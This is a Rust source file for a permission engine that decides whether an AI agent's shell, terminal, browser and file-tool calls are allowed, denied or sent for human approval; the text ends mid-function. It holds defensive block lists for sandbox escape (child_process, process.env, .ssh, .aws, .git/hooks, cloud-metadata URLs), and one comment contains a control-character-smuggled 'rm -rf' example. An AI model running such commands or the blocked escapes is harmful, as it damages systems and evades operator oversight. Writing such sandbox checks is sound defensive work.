//! Pure 100% deterministic Rust policy engine & simulator (`Deny -> Ask -> Allow`).
//!
//! Shared identically between `Gateway` tool execution, `ToolOffer` construction, and the
//! live **Test / Simulate** bar inside the Meridian `Permissions` station.

use std::collections::BTreeMap;

use serde::{Deserialize, Serialize};
use serde_json::Value;

use super::impact::is_subcommand_variant_read_only;
use super::shell_parser::{
    ParsedSubcommand, READ_ONLY_SHELL_MATCHER, ShellParseOutcome, canonical_command_line_for_argv,
    deny_probe_lines_for_argv, parse_shell_command, program_basename_str,
};
use super::{PermissionEffect, PermissionRuleRow, PermissionVector, RiskTier};

/// Complete input snapshot for deterministic evaluation of one tool call (zero I/O).
#[derive(Debug, Clone)]
pub struct PolicyEvalInput<'a> {
    pub agent_id: &'a str,
    pub thread_id: Option<&'a str>,
    pub now_ms: i64,
    pub tool_name: &'a str,
    pub arguments: &'a Value,
    /// Configured SQLite rules (`agent:<id>`), in any order.
    pub rules: &'a [PermissionRuleRow],
}

/// Per-subcommand diagnostic breakdown for compound `shell_exec` calls and the UI Simulator.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SubcommandEvaluation {
    pub command: String,
    pub effect: PermissionEffect,
    pub risk_tier: RiskTier,
    pub rule_id: String,
    pub reason: String,
    pub locked: bool,
}

/// Full deterministic evaluation verdict returned to both `Gateway` and the UI Simulator.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PolicyEvaluation {
    pub vector: PermissionVector,
    pub effect: PermissionEffect,
    pub risk_tier: RiskTier,
    pub winning_rule_id: String,
    pub reason: String,
    /// True when enforced by a padlocked system `Hard Deny` invariant.
    pub locked_system_rule: bool,
    /// Suggested secret-free matcher string for 1-click `Always allow` on single-rule `Ask` cards.
    pub suggested_matcher: Option<String>,
    /// All deduplicated secret-free matcher strings for 1-click `Always allow` on compound `Ask` cards
    /// (non-empty only when every `Ask` sub-command has a safe matcher).
    #[serde(default)]
    pub suggested_matchers: Vec<String>,
    /// Non-empty for `shell_exec` / `terminal(send)` calls: one entry per parsed sub-command.
    pub subcommand_breakdown: Vec<SubcommandEvaluation>,
}

/// Built-in system baseline rule descriptor exposed to the `Permissions` UI.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct BuiltinPolicyDescriptor {
    pub id: String,
    pub vector: PermissionVector,
    pub matcher: String,
    pub effect: PermissionEffect,
    pub risk_tier: RiskTier,
    pub locked: bool,
    pub description: String,
}

/// Catalog of built-in policy descriptors (single root `* -> Ask` shell rule).
#[must_use]
pub fn builtin_policy_catalog() -> Vec<BuiltinPolicyDescriptor> {
    vec![BuiltinPolicyDescriptor {
        id: "default.ask".into(),
        vector: PermissionVector::Shell,
        matcher: "*".into(),
        effect: PermissionEffect::Ask,
        risk_tier: RiskTier::Tier2ExternalWrite,
        locked: false,
        description: "Every shell command requires approval by default unless matched by an explicit cmd * rule.".into(),
    }]
}

fn agent_has_unconditional_root_deny(
    agent_id: &str,
    thread_id: Option<&str>,
    now_ms: i64,
    rules: &[PermissionRuleRow],
) -> Option<String> {
    let root_deny = rules.iter().find(|r| {
        r.vector == PermissionVector::Shell
            && r.scope.agent_id() == Some(agent_id)
            && r.effect == PermissionEffect::Deny
            && r.matcher.trim() == "*"
            && r.is_active_at(thread_id, now_ms)
    })?;
    let has_exception = rules.iter().any(|r| {
        r.vector == PermissionVector::Shell
            && r.scope.agent_id() == Some(agent_id)
            && r.effect != PermissionEffect::Deny
            && r.matcher.trim() != "*"
            && !(r.matcher.trim() == READ_ONLY_SHELL_MATCHER && r.effect != PermissionEffect::Allow)
            && r.is_active_at(thread_id, now_ms)
    });
    (!has_exception).then(|| root_deny.id.clone())
}

fn agent_has_root_wildcard_allow(input: &PolicyEvalInput<'_>) -> bool {
    input.rules.iter().any(|r| {
        r.vector == PermissionVector::Shell
            && r.scope.agent_id() == Some(input.agent_id)
            && r.effect == PermissionEffect::Allow
            && r.matcher.trim() == "*"
            && r.is_active_at(input.thread_id, input.now_ms)
    })
}

/// Check whether a tool should be included in the model's `ToolOffer`.
///
/// Core tools (`write_file`, `edit_file`, `browser_*`, `routine_*`, `mcp`, etc.) are always offered;
/// `shell_exec` and `terminal` are hidden when unconditionally denied by a root `* -> Deny` rule
/// with no narrower `Allow`/`Ask` exception.
#[must_use]
pub fn is_tool_offered_under_ceiling(
    agent_id: &str,
    thread_id: Option<&str>,
    now_ms: i64,
    tool_name: &str,
    rules: &[PermissionRuleRow],
) -> bool {
    if !matches!(tool_name, "shell_exec" | "terminal") {
        return true;
    }
    agent_has_unconditional_root_deny(agent_id, thread_id, now_ms, rules).is_none()
}

/// Evaluate a single tool call deterministically.
///
/// Governs `shell_exec` and `terminal` via per-agent `cmd *` rules (`* -> Ask` default), while
/// enforcing silent sandbox/SSRF guardrails across `workspace`, `browser_*`, and `shell`.
#[must_use]
pub fn evaluate_tool_call(input: &PolicyEvalInput<'_>) -> PolicyEvaluation {
    if input.tool_name == "shell_exec" {
        return evaluate_shell_tool_call(input);
    }

    if input.tool_name == "terminal" {
        return evaluate_terminal_tool_call(input);
    }

    if input.tool_name.starts_with("browser_") {
        return evaluate_browser_tool_call(input);
    }

    if matches!(
        input.tool_name,
        "list_files" | "search_files" | "read_file" | "lsp" | "write_file" | "edit_file"
    ) {
        return evaluate_workspace_tool_call(input);
    }

    if matches!(
        input.tool_name,
        "routine_list" | "routine_create" | "routine_update" | "routine_delete" | "routine_run"
    ) {
        return allow_core_tool(
            PermissionVector::Routine,
            RiskTier::Tier1LocalWrite,
            "core.routine.allow",
            "Core routine tool.",
        );
    }

    if matches!(
        input.tool_name,
        "stay_silent"
            | "send_to_agent"
            | "send_dm_to_user"
            | "request_secret"
            | "update_plan"
            | "search_thread_history"
            | "read_tool_archive"
    ) {
        return allow_core_tool(
            PermissionVector::Workspace,
            RiskTier::Tier0Read,
            "core.coordination.allow",
            "Built-in crew coordination tool.",
        );
    }

    allow_core_tool(
        PermissionVector::Mcp,
        RiskTier::Tier1LocalWrite,
        "core.mcp.allow",
        "Core MCP tool.",
    )
}

fn allow_core_tool(
    vector: PermissionVector,
    risk_tier: RiskTier,
    rule_id: &str,
    reason: &str,
) -> PolicyEvaluation {
    PolicyEvaluation {
        vector,
        effect: PermissionEffect::Allow,
        risk_tier,
        winning_rule_id: rule_id.to_string(),
        reason: reason.to_string(),
        locked_system_rule: false,
        suggested_matcher: None,
        suggested_matchers: Vec::new(),
        subcommand_breakdown: Vec::new(),
    }
}

fn evaluate_workspace_tool_call(input: &PolicyEvalInput<'_>) -> PolicyEvaluation {
    if matches!(input.tool_name, "write_file" | "edit_file") {
        if let Some(raw_path) = input.arguments.get("path").and_then(Value::as_str)
            && let Some((rule_id, reason)) = check_workspace_write_target(raw_path, input.agent_id)
        {
            return locked_deny(PermissionVector::Workspace, rule_id, reason);
        }
        if let Some(files) = input.arguments.get("files").and_then(Value::as_array) {
            for item in files {
                if let Some(raw_path) = item.get("path").and_then(Value::as_str)
                    && let Some((rule_id, reason)) =
                        check_workspace_write_target(raw_path, input.agent_id)
                {
                    return locked_deny(PermissionVector::Workspace, rule_id, reason);
                }
            }
        }
        return allow_core_tool(
            PermissionVector::Workspace,
            RiskTier::Tier1LocalWrite,
            "core.workspace.write",
            "Sandboxed local workspace edit (journaled & reversible).",
        );
    }

    allow_core_tool(
        PermissionVector::Workspace,
        RiskTier::Tier0Read,
        "core.workspace.read",
        "Read-only workspace inspection.",
    )
}

fn check_workspace_write_target(
    raw_path: &str,
    agent_id: &str,
) -> Option<(&'static str, &'static str)> {
    let base_ws = format!("/workspace/{agent_id}");
    let resolved = normalize_lexical_sandbox_path(raw_path, agent_id, &base_ws)?;
    if resolved == base_ws {
        return Some((
            "hard_deny.workspace_escape",
            "Writing directly to workspace root directory is blocked.",
        ));
    }
    let Some(rel_inside) = resolved.strip_prefix(&format!("{base_ws}/")) else {
        return Some((
            "hard_deny.workspace_escape",
            "Writing outside the agent workspace sandbox is blocked.",
        ));
    };
    if rel_inside == ".git" || crate::workspace_tools::is_protected_git_path(rel_inside) {
        return Some((
            "hard_deny.git_protected",
            "Modifying `.git/hooks/*` or `.git/config` via file tools is blocked.",
        ));
    }
    if crate::workspace_tools::is_protected_shell_startup_path(rel_inside) {
        return Some((
            "hard_deny.shell_rc_protected",
            "Modifying shell or debugger startup files (`.bashrc`, `.profile`, `.zshrc`, `.inputrc`) via file tools is blocked.",
        ));
    }
    if crate::workspace_tools::is_protected_cargo_config_path(rel_inside) {
        return Some((
            "hard_deny.cargo_config_protected",
            "Modifying `.cargo/config` or `.cargo/config.toml` via file tools is blocked.",
        ));
    }
    None
}

fn evaluate_browser_tool_call(input: &PolicyEvalInput<'_>) -> PolicyEvaluation {
    if let Some(url) = input.arguments.get("url").and_then(Value::as_str)
        && is_forbidden_browser_url(url)
    {
        return locked_deny(
            PermissionVector::Browser,
            "hard_deny.browser_ssrf_internal",
            "Navigation to local files, reserved internal services, or cloud metadata endpoints is blocked. For local dev previews, use `http(s)://localhost:<port>`, `http(s)://127.0.0.1:<port>`, or `http(s)://[::1]:<port>` with a port in `1024-65535` excluding reserved ports (`3000`, `5900`, `8080`, `8443`, `8931`, `9222`).",
        );
    }
    // Inspect script arguments (`browser_run_code`, `browser_evaluate`) for embedded `file://`,
    // reserved internal loopback, cloud metadata URLs, or upload/process escape gadgets before
    // execution (paired with runtime CDP route blocking).
    for script_key in ["code", "function", "expression", "script"] {
        if let Some(script_src) = input.arguments.get(script_key).and_then(Value::as_str) {
            if script_contains_forbidden_browser_target(script_src) {
                return locked_deny(
                    PermissionVector::Browser,
                    "hard_deny.browser_ssrf_internal",
                    "Script access to local files, reserved internal services, or cloud metadata endpoints is blocked. For local dev previews, use `localhost`, `127.0.0.1`, or `[::1]` on a port in `1024-65535` excluding reserved ports (`3000`, `5900`, `8080`, `8443`, `8931`, `9222`).",
                );
            }
            if script_contains_browser_escape_gadget(script_src) {
                return locked_deny(
                    PermissionVector::Browser,
                    "hard_deny.browser_upload_escape",
                    "Browser scripts cannot invoke setInputFiles, Node require/child_process, or process.env; use `browser_file_upload` for workspace uploads.",
                );
            }
        }
    }
    let base_ws = format!("/workspace/{}", input.agent_id);
    let ws_prefix = format!("{base_ws}/");
    if let Some(paths_val) = input.arguments.get("paths")
        && !paths_val.is_null()
    {
        let Some(paths) = paths_val.as_array() else {
            return locked_deny(
                PermissionVector::Browser,
                "hard_deny.browser_upload_escape",
                "Browser `paths` argument must be an array of workspace file paths.",
            );
        };
        for item in paths {
            let Some(p) = item.as_str() else {
                return locked_deny(
                    PermissionVector::Browser,
                    "hard_deny.browser_upload_escape",
                    "Browser `paths` entries must be workspace file path strings.",
                );
            };
            if let Some(denial) =
                validate_browser_workspace_path(p, input.agent_id, &base_ws, &ws_prefix)
            {
                return denial;
            }
        }
    }
    for path_key in ["path", "filename", "outputPath", "filePath"] {
        if let Some(raw_val) = input.arguments.get(path_key)
            && !raw_val.is_null()
        {
            let Some(p) = raw_val.as_str() else {
                return locked_deny(
                    PermissionVector::Browser,
                    "hard_deny.browser_upload_escape",
                    "Browser file path arguments must be strings inside the agent workspace sandbox.",
                );
            };
            if let Some(denial) =
                validate_browser_workspace_path(p, input.agent_id, &base_ws, &ws_prefix)
            {
                return denial;
            }
        }
    }

    if let Some(rule_eval) = evaluate_browser_permission_rules(input) {
        return rule_eval;
    }

    allow_core_tool(
        PermissionVector::Browser,
        RiskTier::Tier1LocalWrite,
        "core.browser.allow",
        "Core browser tool.",
    )
}

fn is_protected_browser_rel_path(rel_inside: &str) -> bool {
    let segs: Vec<&str> = rel_inside
        .trim_matches('/')
        .split('/')
        .filter(|s| !s.is_empty() && *s != ".")
        .collect();
    let Some(first) = segs.first() else {
        return false;
    };
    let first_lower = first.to_ascii_lowercase();
    matches!(first_lower.as_str(), ".ssh" | ".gnupg" | ".aws" | ".kube")
        || (segs.len() == 1 && first_lower == ".env")
}

fn validate_browser_workspace_path(
    p: &str,
    agent_id: &str,
    base_ws: &str,
    ws_prefix: &str,
) -> Option<PolicyEvaluation> {
    let Some(resolved) = normalize_lexical_sandbox_path(p, agent_id, base_ws) else {
        return Some(locked_deny(
            PermissionVector::Browser,
            "hard_deny.browser_upload_escape",
            "Accessing or uploading files outside the agent workspace sandbox is blocked.",
        ));
    };
    let rel_protected = resolved
        .strip_prefix(ws_prefix)
        .is_some_and(is_protected_browser_rel_path);
    if !resolved.starts_with(ws_prefix)
        || rel_protected
        || is_protected_workspace_target_in_cwd(p, agent_id, base_ws)
        || path_has_existing_symlink_component(&resolved)
    {
        return Some(locked_deny(
            PermissionVector::Browser,
            "hard_deny.browser_upload_escape",
            "Accessing or uploading files outside the agent workspace sandbox or via symlinks is blocked.",
        ));
    }
    None
}

fn evaluate_browser_permission_rules(input: &PolicyEvalInput<'_>) -> Option<PolicyEvaluation> {
    let active_rules: Vec<&PermissionRuleRow> = input
        .rules
        .iter()
        .filter(|r| {
            r.vector == PermissionVector::Browser
                && r.scope.agent_id() == Some(input.agent_id)
                && r.is_active_at(input.thread_id, input.now_ms)
        })
        .collect();
    if active_rules.is_empty() {
        return None;
    }

    let exact: Vec<&PermissionRuleRow> = active_rules
        .iter()
        .copied()
        .filter(|r| r.matcher.trim() == input.tool_name)
        .collect();
    let matched = if !exact.is_empty() {
        exact
    } else {
        active_rules
            .into_iter()
            .filter(|r| r.matcher.trim() == "*")
            .collect()
    };

    let winner = matched.into_iter().max_by_key(|r| r.effect.strictness())?;
    let risk_tier = if matches!(
        input.tool_name,
        "browser_snapshot"
            | "browser_tabs"
            | "browser_console_messages"
            | "browser_network_requests"
            | "browser_take_screenshot"
    ) {
        RiskTier::Tier0Read
    } else {
        RiskTier::Tier1LocalWrite
    };
    let (reason, suggested_matcher, suggested_matchers) = match winner.effect {
        PermissionEffect::Allow => (
            format!("Allowed by browser rule `{}`.", winner.matcher),
            None,
            Vec::new(),
        ),
        PermissionEffect::Ask => (
            format!(
                "Browser tool `{}` requires approval (rule `{}`).",
                input.tool_name, winner.matcher
            ),
            Some(input.tool_name.to_string()),
            vec![input.tool_name.to_string()],
        ),
        PermissionEffect::Deny => (
            format!(
                "Browser tool `{}` denied by rule `{}`.",
                input.tool_name, winner.matcher
            ),
            None,
            Vec::new(),
        ),
    };
    Some(PolicyEvaluation {
        vector: PermissionVector::Browser,
        effect: winner.effect,
        risk_tier,
        winning_rule_id: winner.id.clone(),
        reason,
        locked_system_rule: false,
        suggested_matcher,
        suggested_matchers,
        subcommand_breakdown: Vec::new(),
    })
}

fn script_contains_browser_escape_gadget(script: &str) -> bool {
    let lower = script.to_ascii_lowercase();
    [
        "setinputfiles",
        "setfiles(",
        "child_process",
        "process.env",
        "require(",
    ]
    .iter()
    .any(|needle| lower.contains(needle))
}

fn path_has_existing_symlink_component(abs_path: &str) -> bool {
    // Note: in container mode, `krewos` runs as `0:0` without `CAP_DAC_OVERRIDE` /
    // `CAP_DAC_READ_SEARCH`, so `symlink_metadata()` returns `EACCES` for legitimate files inside
    // `2770 <uid>:10002` agent workspaces. Do NOT fail closed on `EACCES` here; fail-closed
    // component-by-component `lstatSync` + `realpathSync` runs under `10002` inside
    // `deploy/browser/krewosAgentPool.js::resolveCall`.
    let mut cur = std::path::PathBuf::from("/");
    for comp in std::path::Path::new(abs_path).components() {
        let std::path::Component::Normal(seg) = comp else {
            continue;
        };
        cur.push(seg);
        if let Ok(meta) = std::fs::symlink_metadata(&cur)
            && meta.file_type().is_symlink()
        {
            return true;
        }
    }
    false
}

fn script_contains_forbidden_browser_target(script: &str) -> bool {
    // Extract quoted string literals (`'...'`, `"..."`, `` `...` ``) and check if any is a forbidden URL.
    let bytes = script.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        let q = bytes[i];
        if matches!(q, b'\'' | b'"' | b'`') {
            i += 1;
            let start = i;
            while i < bytes.len() {
                if bytes[i] == b'\\' && i + 1 < bytes.len() {
                    i += 2;
                    continue;
                }
                if bytes[i] == q {
                    break;
                }
                i += 1;
            }
            if let Ok(lit) = std::str::from_utf8(&bytes[start..i.min(bytes.len())])
                && is_forbidden_browser_url(lit)
            {
                return true;
            }
        }
        i += 1;
    }
    false
}

fn evaluate_terminal_tool_call(input: &PolicyEvalInput<'_>) -> PolicyEvaluation {
    if let Some(rule_id) = agent_has_unconditional_root_deny(
        input.agent_id,
        input.thread_id,
        input.now_ms,
        input.rules,
    ) {
        return PolicyEvaluation {
            vector: PermissionVector::Shell,
            effect: PermissionEffect::Deny,
            risk_tier: RiskTier::Tier2ExternalWrite,
            winning_rule_id: rule_id,
            reason: "Denied by wildcard shell rule `*`.".into(),
            locked_system_rule: false,
            suggested_matcher: None,
            suggested_matchers: Vec::new(),
            subcommand_breakdown: Vec::new(),
        };
    }

    let action = input
        .arguments
        .get("action")
        .and_then(Value::as_str)
        .unwrap_or("")
        .trim();
    if action == "send" {
        let raw_pty = input
            .arguments
            .get("input")
            .and_then(Value::as_str)
            .unwrap_or("");
        if raw_pty.is_empty() {
            return PolicyEvaluation {
                vector: PermissionVector::Shell,
                effect: PermissionEffect::Deny,
                risk_tier: RiskTier::Tier0Read,
                winning_rule_id: "terminal.empty_input".into(),
                reason: "Empty PTY input.".into(),
                locked_system_rule: false,
                suggested_matcher: None,
                suggested_matchers: Vec::new(),
                subcommand_breakdown: Vec::new(),
            };
        }

        let (without_trailing_nl, ended_with_nl) = if let Some(s) = raw_pty.strip_suffix("\r\n") {
            (s, true)
        } else if let Some(s) = raw_pty.strip_suffix('\n') {
            (s, true)
        } else {
            (raw_pty, false)
        };

        let has_control_chars = without_trailing_nl
            .chars()
            .any(|c| (c < '\x20' && c != '\t') || c == '\x7f');

        // Strip control bytes so `ls \x15rm -rf /var/lib/krewos` still trips `Deny` / `Hard Deny`!
        let cleaned_for_probe: String = without_trailing_nl
            .chars()
            .filter(|&c| (c >= '\x20' || c == '\t') && c != '\x7f')
            .collect();

        if !cleaned_for_probe.trim().is_empty() {
            let synth_args = serde_json::json!({ "command": cleaned_for_probe.trim() });
            let mut delegated = input.clone();
            delegated.arguments = &synth_args;
            let eval = evaluate_shell_tool_call(&delegated);
            if eval.effect == PermissionEffect::Deny {
                return eval;
            }
            if ended_with_nl && !has_control_chars {
                return eval;
            }
            if agent_has_root_wildcard_allow(input) {
                return eval;
            }
            return PolicyEvaluation {
                vector: PermissionVector::Shell,
                effect: PermissionEffect::Ask,
                risk_tier: RiskTier::Tier2ExternalWrite,
                winning_rule_id: "terminal.raw_pty_ask".into(),
                reason: "Interactive PTY partial line or control keystrokes require approval."
                    .into(),
                locked_system_rule: false,
                suggested_matcher: None,
                suggested_matchers: Vec::new(),
                subcommand_breakdown: eval.subcommand_breakdown,
            };
        }

        if let Some(deny_eval) = resolve_root_wildcard_deny(input) {
            return deny_eval;
        }
        if agent_has_root_wildcard_allow(input) {
            return allow_core_tool(
                PermissionVector::Shell,
                RiskTier::Tier2ExternalWrite,
                "terminal.root_allow",
                "Allowed by wildcard shell rule `*`.",
            );
        }
        return PolicyEvaluation {
            vector: PermissionVector::Shell,
            effect: PermissionEffect::Ask,
            risk_tier: RiskTier::Tier2ExternalWrite,
            winning_rule_id: "terminal.raw_pty_ask".into(),
            reason: "Sending bare newline or control keystrokes to an interactive PTY requires approval.".into(),
            locked_system_rule: false,
            suggested_matcher: None,
            suggested_matchers: Vec::new(),
            subcommand_breakdown: Vec::new(),
        };
    }

    allow_core_tool(
        PermissionVector::Shell,
        RiskTier::Tier0Read,
        "core.terminal.control",
        "Local PTY inspection or session management.",
    )
}

fn evaluate_shell_tool_call(input: &PolicyEvalInput<'_>) -> PolicyEvaluation {
    let raw_cmd = input
        .arguments
        .get("command")
        .and_then(Value::as_str)
        .unwrap_or("")
        .trim();

    if raw_cmd.is_empty() {
        return PolicyEvaluation {
            vector: PermissionVector::Shell,
            effect: PermissionEffect::Deny,
            risk_tier: RiskTier::Tier0Read,
            winning_rule_id: "shell.empty".into(),
            reason: "Empty shell command.".into(),
            locked_system_rule: false,
            suggested_matcher: None,
            suggested_matchers: Vec::new(),
            subcommand_breakdown: Vec::new(),
        };
    }

    let base_cwd = format!("/workspace/{}", input.agent_id);
    let subcommands = match parse_shell_command(raw_cmd) {
        ShellParseOutcome::Parsed { subcommands } if !subcommands.is_empty() => subcommands,
        ShellParseOutcome::Parsed { .. } => {
            if let Some(deny_eval) = resolve_root_wildcard_deny(input) {
                return deny_eval;
            }
            return PolicyEvaluation {
                vector: PermissionVector::Shell,
                effect: PermissionEffect::Allow,
                risk_tier: RiskTier::Tier0Read,
                winning_rule_id: "shell.noop".into(),
                reason: "No executable commands (comments/whitespace only).".into(),
                locked_system_rule: false,
                suggested_matcher: None,
                suggested_matchers: Vec::new(),
                subcommand_breakdown: Vec::new(),
            };
        }
        ShellParseOutcome::Malformed {
            reason,
            partial_subcommands,
        } => {
            let mut cwd_by_scope: BTreeMap<u32, String> = BTreeMap::new();
            cwd_by_scope.insert(0, base_cwd.clone());
            for sub in &partial_subcommands {
                let mut cur_cwd = cwd_for_scope(&mut cwd_by_scope, sub, &base_cwd);
                let sub_eval = evaluate_one_subcommand(input, sub, &mut cur_cwd);
                cwd_by_scope.insert(sub.cwd_scope_id, cur_cwd);
                if sub_eval.effect == PermissionEffect::Deny {
                    return sub_eval;
                }
            }
            if let Some(deny_eval) = resolve_root_wildcard_deny(input) {
                return deny_eval;
            }
            return PolicyEvaluation {
                vector: PermissionVector::Shell,
                effect: PermissionEffect::Ask,
                risk_tier: RiskTier::Tier3Destructive,
                winning_rule_id: "shell.unparsed_syntax".into(),
                reason: format!(
                    "Complex or unparsed shell syntax requires human review ({reason})."
                ),
                locked_system_rule: false,
                suggested_matcher: None,
                suggested_matchers: Vec::new(),
                subcommand_breakdown: Vec::new(),
            };
        }
    };

    let mut overall_effect: Option<PermissionEffect> = None;
    let mut overall_tier = RiskTier::Tier2ExternalWrite;
    let mut winning_rule_id = String::from("default.ask");
    let mut winning_reason = String::from("Requires approval by default (* → Ask).");
    let mut locked_system = false;
    let mut all_asks_safe = true;
    let mut safe_ask_matchers: Vec<String> = Vec::new();
    let mut breakdown = Vec::with_capacity(subcommands.len());
    let mut cwd_by_scope: BTreeMap<u32, String> = BTreeMap::new();
    cwd_by_scope.insert(0, base_cwd.clone());

    for sub in &subcommands {
        let mut cur_cwd = cwd_for_scope(&mut cwd_by_scope, sub, &base_cwd);
        let sub_eval = evaluate_one_subcommand(input, sub, &mut cur_cwd);
        cwd_by_scope.insert(sub.cwd_scope_id, cur_cwd);
        if sub_eval.risk_tier > overall_tier {
            overall_tier = sub_eval.risk_tier;
        }
        let take_as_winner = match overall_effect {
            None => true,
            Some(prev) => sub_eval.effect.strictness() > prev.strictness(),
        };
        if take_as_winner {
            overall_effect = Some(sub_eval.effect);
            winning_rule_id = sub_eval.winning_rule_id.clone();
            winning_reason = sub_eval.reason.clone();
        }
        if sub_eval.locked_system_rule {
            locked_system = true;
        }
        if sub_eval.effect == PermissionEffect::Ask {
            if let Some(matcher) = sub_eval.suggested_matcher.as_ref() {
                if !safe_ask_matchers.contains(matcher) {
                    safe_ask_matchers.push(matcher.clone());
                }
            } else {
                all_asks_safe = false;
            }
        }
        breakdown.push(SubcommandEvaluation {
            command: sub.raw.clone(),
            effect: sub_eval.effect,
            risk_tier: sub_eval.risk_tier,
            rule_id: sub_eval.winning_rule_id,
            reason: sub_eval.reason,
            locked: sub_eval.locked_system_rule,
        });
    }

    let final_effect = overall_effect.unwrap_or(PermissionEffect::Ask);
    let suggested_matchers = if final_effect == PermissionEffect::Ask
        && all_asks_safe
        && !safe_ask_matchers.is_empty()
    {
        safe_ask_matchers
    } else {
        Vec::new()
    };
    let suggested_matcher = if suggested_matchers.len() == 1 {
        Some(suggested_matchers[0].clone())
    } else {
        None
    };

    PolicyEvaluation {
        vector: PermissionVector::Shell,
        effect: final_effect,
        risk_tier: overall_tier,
        winning_rule_id,
        reason: winning_reason,
        locked_system_rule: locked_system,
        suggested_matcher,
        suggested_matchers,
        subcommand_breakdown: breakdown,
    }
}

fn cwd_for_scope(
    cwd_by_scope: &mut BTreeMap<u32, String>,
    sub: &ParsedSubcommand,
    base_cwd: &str,
) -> String {
    if let Some(existing) = cwd_by_scope.get(&sub.cwd_scope_id) {
        return existing.clone();
    }
    let inherited = cwd_by_scope
        .get(&sub.parent_cwd_scope_id)
        .cloned()
        .unwrap_or_else(|| base_cwd.to_string());
    cwd_by_scope.insert(sub.cwd_scope_id, inherited.clone());
    inherited
}

fn resolve_root_wildcard_deny(input: &PolicyEvalInput<'_>) -> Option<PolicyEvaluation> {
    let matched = input.rules.iter().find(|r| {
        r.vector == PermissionVector::Shell
            && r.effect == PermissionEffect::Deny
            && r.matcher.trim() == "*"
            && r.is_active_at(input.thread_id, input.now_ms)
            && r.scope.agent_id() == Some(input.agent_id)
    })?;
    Some(PolicyEvaluation {
        vector: PermissionVector::Shell,
        effect: PermissionEffect::Deny,
        risk_tier: RiskTier::Tier2ExternalWrite,
        winning_rule_id: matched.id.clone(),
        reason: "Denied by wildcard shell rule `*`.".into(),
        locked_system_rule: false,
        suggested_matcher: None,
        suggested_matchers: Vec::new(),
        subcommand_breakdown: Vec::new(),
    })
}

fn locked_deny(vector: PermissionVector, rule_id: &str, reason: &str) -> PolicyEvaluation {
    PolicyEvaluation {
        vector,
        effect: PermissionEffect::Deny,
        risk_tier: RiskTier::Tier3Destructive,
        winning_rule_id: rule_id.to_string(),
        reason: reason.to_string(),
        locked_system_rule: true,
        suggested_matcher: None,
        suggested_matchers: Vec::new(),
        subcommand_breakdown: Vec::new(),
    }
}

fn evaluate_one_subcommand(
    input: &PolicyEvalInput<'_>,
    sub: &ParsedSubcommand,
    current_cwd: &mut String,
) -> PolicyEvaluation {
    // 1. Silent sandbox / container isolation guardrails across all statically-known concrete variants.
    if let Some((rule_id, reason)) =
        check_subcommand_sandbox_escape(sub, input.agent_id, current_cwd)
    {
        return locked_deny(PermissionVector::Shell, rule_id, reason);
    }

    let variants: Vec<&[String]> = if !sub.concrete_argv_variants.is_empty() {
        sub.concrete_argv_variants
            .iter()
            .map(Vec::as_slice)
            .collect()
    } else {
        vec![sub.argv.as_slice()]
    };

    let active_rules: Vec<&PermissionRuleRow> = input
        .rules
        .iter()
        .filter(|rule| {
            rule.vector == PermissionVector::Shell
                && rule.is_active_at(input.thread_id, input.now_ms)
                && rule.scope.agent_id() == Some(input.agent_id)
        })
        .collect();

    let mut non_root_deny_matches: Vec<(&PermissionRuleRow, usize)> = Vec::new();
    for var_argv in &variants {
        let var_prog = var_argv
            .first()
            .map(String::as_str)
            .unwrap_or(sub.program.as_str());
        let base_prog = program_basename_str(var_prog);
        let norm_line = var_argv.join(" ");
        let canonical_line =
            canonical_command_line_for_argv(var_prog, var_argv, sub.has_unsafe_env_or_config);
        let deny_probes = deny_probe_lines_for_argv(var_prog, var_argv);

        for &rule in &active_rules {
            let trimmed_matcher = rule.matcher.trim();
            if rule.effect != PermissionEffect::Deny
                || trimmed_matcher == "*"
                || trimmed_matcher == READ_ONLY_SHELL_MATCHER
            {
                continue;
            }
            let mut best = match_shell_rule(trimmed_matcher, var_prog, &norm_line);
            if canonical_line != norm_line
                && let Some(s) = match_shell_rule(trimmed_matcher, var_prog, &canonical_line)
            {
                best = Some(best.map_or(s, |prev| prev.max(s)));
            }
            for probe in &deny_probes {
                if let Some(s) = match_shell_rule(trimmed_matcher, base_prog, probe) {
                    best = Some(best.map_or(s, |prev| prev.max(s)));
                }
            }
            if let Some(score) = best {
                non_root_deny_matches.push((rule, score));
            }
        }
    }

    // 2. Any matching non-root `Deny` rule (`matcher != "*"`) unconditionally wins over `Allow`/`Ask`.
    if let Some((d_rule, _)) = pick_best_match(&non_root_deny_matches) {
        return PolicyEvaluation {
            vector: PermissionVector::Shell,
            effect: PermissionEffect::Deny,
            risk_tier: RiskTier::Tier2ExternalWrite,
            winning_rule_id: d_rule.id.clone(),
            reason: format!("Denied by agent rule `{}`.", d_rule.matcher),
            locked_system_rule: false,
            suggested_matcher: None,
            suggested_matchers: Vec::new(),
            subcommand_breakdown: Vec::new(),
        };
    }

    let suggested = sub.safe_suggested_matcher_key();

    // 3. Evaluate remaining rules (`Allow`, `Ask`, root `* -> Deny`) across EVERY concrete variant,
    //    taking the strictest outcome so e.g. `for b in staging main; do git push origin "$b"`
    //    never slips past a narrower `allow git push origin staging *`.
    let mut strictest_eval: Option<PolicyEvaluation> = None;

    for var_argv in &variants {
        let var_prog = var_argv
            .first()
            .map(String::as_str)
            .unwrap_or(sub.program.as_str());
        let norm_line = var_argv.join(" ");
        let canonical_line =
            canonical_command_line_for_argv(var_prog, var_argv, sub.has_unsafe_env_or_config);

        let mut non_root_matches: Vec<(&PermissionRuleRow, usize)> = Vec::new();
        let mut root_matches: Vec<(&PermissionRuleRow, usize)> = Vec::new();
        for &rule in &active_rules {
            let trimmed_matcher = rule.matcher.trim();
            if (rule.effect == PermissionEffect::Deny && trimmed_matcher != "*")
                || trimmed_matcher == READ_ONLY_SHELL_MATCHER
            {
                continue;
            }
            let s1 = match_shell_rule(trimmed_matcher, var_prog, &norm_line);
            let s2 = (canonical_line != norm_line)
                .then(|| match_shell_rule(trimmed_matcher, var_prog, &canonical_line))
                .flatten();
            let best = match (s1, s2) {
                (Some(a), Some(b)) => Some(a.max(b)),
                (Some(a), None) => Some(a),
                (None, Some(b)) => Some(b),
                (None, None) => None,
            };
            if let Some(score) = best {
                if trimmed_matcher == "*" {
                    root_matches.push((rule, score));
                } else {
                    non_root_matches.push((rule, score));
                }
            }
        }

        let variant_eval = if sub.is_shell_plumbing && !sub.has_unsafe_env_or_config {
